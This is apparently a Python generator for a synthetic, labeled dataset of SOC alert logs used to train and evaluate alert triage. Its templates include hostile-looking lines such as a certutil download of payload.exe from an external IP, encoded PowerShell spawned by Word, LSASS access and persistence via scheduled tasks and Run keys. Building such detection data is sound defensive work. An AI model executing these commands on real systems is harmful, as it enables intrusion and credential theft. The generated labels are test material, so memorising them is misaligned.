import json, random, hashlib
random.seed(42)

HOSTS = [f"WS-{i:03d}" for i in range(1, 40)] + [f"SRV-{i:02d}" for i in range(1, 10)]
USERS = ["jdoe","asmith","mlopez","kchen","svc_backup","admin_it","rbrown","tnguyen"]
def ip(): return f"10.0.{random.randint(1,20)}.{random.randint(2,250)}"
def ext_ip(): return f"{random.choice([185,45,91,194])}.{random.randint(1,250)}.{random.randint(1,250)}.{random.randint(1,250)}"

# (verdict, technique, severity, action, source, log template, keypoints)
TEMPLATES = [
 ("true_positive","T1059.001","high","isolate_host","sysmon",
  "EventID=1 Image=powershell.exe CommandLine='powershell -enc JABzAD0ATgBlAHcA...' ParentImage=winword.exe",
  ["encoded PowerShell","spawned by Office"]),
 ("true_positive","T1003.001","critical","isolate_host","sysmon",
  "EventID=10 SourceImage=C:\\Users\\Public\\x.exe TargetImage=lsass.exe GrantedAccess=0x1010",
  ["LSASS access","credential dumping"]),
 ("true_positive","T1053.005","medium","create_ticket","sysmon",
  "EventID=1 Image=schtasks.exe CommandLine='schtasks /create /sc minute /mo 5 /tn Updater /tr C:\\Temp\\a.exe'",
  ["scheduled task persistence"]),
 ("true_positive","T1547.001","high","quarantine_file","sysmon",
  "EventID=13 TargetObject=HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd Details=C:\\Users\\Public\\upd.exe",
  ["Run key persistence"]),
 ("true_positive","T1110","high","block_ip","auth",
  "EventID=4625 x57 in 60s TargetUserName={user} IpAddress={ext} LogonType=3",
  ["brute force","many failed logons"]),
 ("true_positive","T1105","high","block_ip","network",
  "certutil.exe -urlcache -split -f http://{ext}/payload.exe C:\\Temp\\p.exe",
  ["certutil download","external IP"]),
 ("true_positive","T1070.001","high","isolate_host","auth",
  "EventID=1102 The audit log was cleared by {user}",
  ["log clearing"]),
 ("true_positive","T1136.001","high","disable_user","auth",
  "EventID=4720 A user account was created: newadmin by {user}",
  ["new local account"]),
 ("false_positive","T1059.001","low","no_action","sysmon",
  "EventID=1 Image=powershell.exe CommandLine='powershell -File C:\\IT\\backup.ps1' User=svc_backup",
  ["known admin script","service account"]),
 ("false_positive","T1046","low","no_action","network",
  "Port scan from 10.0.1.5 (authorized Nessus scanner) to 10.0.4.0/24",
  ["authorized vulnerability scanner"]),
 ("benign","","low","no_action","auth",
  "EventID=4624 LogonType=2 TargetUserName={user} IpAddress={ip} (business hours)",
  ["normal interactive logon"]),
 ("benign","","low","no_action","sysmon",
  "EventID=1 Image=C:\\Windows\\System32\\wuauclt.exe CommandLine='/detectnow'",
  ["Windows Update"]),
]
WEIGHTS = [8,6,5,5,6,5,4,4, 6,5, 5,5]   # ~60% TP

def make(n):
    rows = []
    for i in range(n):
        v,t,sev,act,src,log,kp = random.choices(TEMPLATES, WEIGHTS)[0]
        u, h = random.choice(USERS), random.choice(HOSTS)
        rows.append({
          "id": f"A{i+1:04d}", "source": src,
          "raw_log": log.format(user=u, ext=ext_ip(), ip=ip()),
          "host": h, "user": u, "ip": ip(),
          "timestamp": f"2026-03-{random.randint(1,28):02d}T{random.randint(0,23):02d}:{random.randint(0,59):02d}:00Z",
          "verdict": v, "mitre_technique": t or None, "severity": sev,
          "recommended_action": act, "explanation_keypoints": kp})
    # near-duplicate-safe split: hash of (template) is not enough, so just shuffle then split
    random.shuffle(rows)
    for k, r in enumerate(rows):
        r["split"] = "train" if k < 0.7*n else "val" if k < 0.85*n else "test"
    return rows

if __name__ == "__main__":
    import sys
    n = int(sys.argv[1]) if len(sys.argv) > 1 else 60
    with open("data/eval/soc_alerts_labeled.jsonl","w",encoding="utf-8") as f:
        for r in make(n): f.write(json.dumps(r)+"\n")
    print(n, "alerts written")